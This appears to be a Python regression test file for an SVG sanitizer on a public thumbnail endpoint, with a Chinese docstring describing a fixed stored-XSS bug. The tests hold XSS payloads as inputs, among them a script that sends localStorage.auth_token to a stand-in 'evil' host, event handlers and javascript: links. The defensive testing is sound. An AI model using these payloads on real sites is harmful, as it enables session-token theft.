"""回归：公开缩略图端点必须净化 SVG，且带沙箱 CSP。

背景（P0 缺陷，2026-12-04 修复）：
``GET /api/v1/published-items/{id}/thumbnail`` 是**公开、无需登录**的端点，
它把模型产出的 deck SVG 以 ``image/svg+xml`` 原样返回，既没有净化也没有
CSP。而 PPT 的"禁止 script"是提示词约束、不是强制 —— 任何用户发布一份
首图带 ``<script>`` 的 PPT，把缩略图链接发给别人，浏览器直接导航即在平台
同源执行脚本（可读 ``localStorage.auth_token``）。

修复：统一走 ``app/services/svg_sanitize.sanitize_svg`` 白名单，
并附带 ``Content-Security-Policy: ... sandbox`` + ``nosniff``。
"""

from __future__ import annotations


from app.services.svg_sanitize import SVG_RESPONSE_CSP, sanitize_svg


def test_script_element_removed():
    out = sanitize_svg(
        '<svg xmlns="http://www.w3.org/2000/svg">'
        "<script>fetch('https://evil/'+localStorage.auth_token)</script>"
        '<rect width="10" height="10"/>'
        "</svg>"
    )
    assert "script" not in out.lower()
    assert "<rect" in out


def test_event_handler_attribute_removed():
    out = sanitize_svg(
        '<svg xmlns="http://www.w3.org/2000/svg">'
        '<rect width="10" height="10" onload="alert(1)" onclick="x()"/>'
        "</svg>"
    )
    assert "onload" not in out.lower()
    assert "onclick" not in out.lower()
    assert "<rect" in out


def test_foreign_object_removed_with_subtree():
    out = sanitize_svg(
        '<svg xmlns="http://www.w3.org/2000/svg">'
        "<foreignObject><body xmlns='http://www.w3.org/1999/xhtml'>"
        "<script>alert(1)</script></body></foreignObject>"
        "</svg>"
    )
    assert "foreignobject" not in out.lower()
    assert "alert" not in out.lower()


def test_javascript_href_removed():
    out = sanitize_svg(
        '<svg xmlns="http://www.w3.org/2000/svg">'
        '<a href="javascript:alert(1)"><text>click</text></a>'
        "</svg>"
    )
    assert "javascript:" not in out.lower()


def test_entity_encoded_javascript_removed():
    """实体编码在 XML 解析时已还原，无法靠编码绕过。"""
    out = sanitize_svg(
        '<svg xmlns="http://www.w3.org/2000/svg">'
        '<a href="javascript&#58;alert(1)"><text>x</text></a>'
        "</svg>"
    )
    assert "javascript" not in out.lower()


def test_malformed_svg_falls_back_to_text():
    """解析失败时返回空串，绝不放行原样内容（连剥标签后的正文也不输出）。"""
    out = sanitize_svg("<svg><script>alert(1)</script>")
    assert "<script" not in out.lower()
    assert out.strip() == ""


def test_legit_svg_preserved():
    svg = (
        '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1280 720">'
        '<rect x="0" y="0" width="1280" height="720" fill="var(--surface-1)"/>'
        '<text x="64" y="120" font-size="48" fill="#18181b">标题</text>'
        "</svg>"
    )
    out = sanitize_svg(svg)
    assert "viewBox" in out or "viewbox" in out.lower()
    assert "标题" in out
    assert "<rect" in out


def test_csp_declares_sandbox():
    """响应头 CSP 必须带 sandbox（浏览器按独立源处理文档）。"""
    assert "sandbox" in SVG_RESPONSE_CSP
    assert "default-src 'none'" in SVG_RESPONSE_CSP
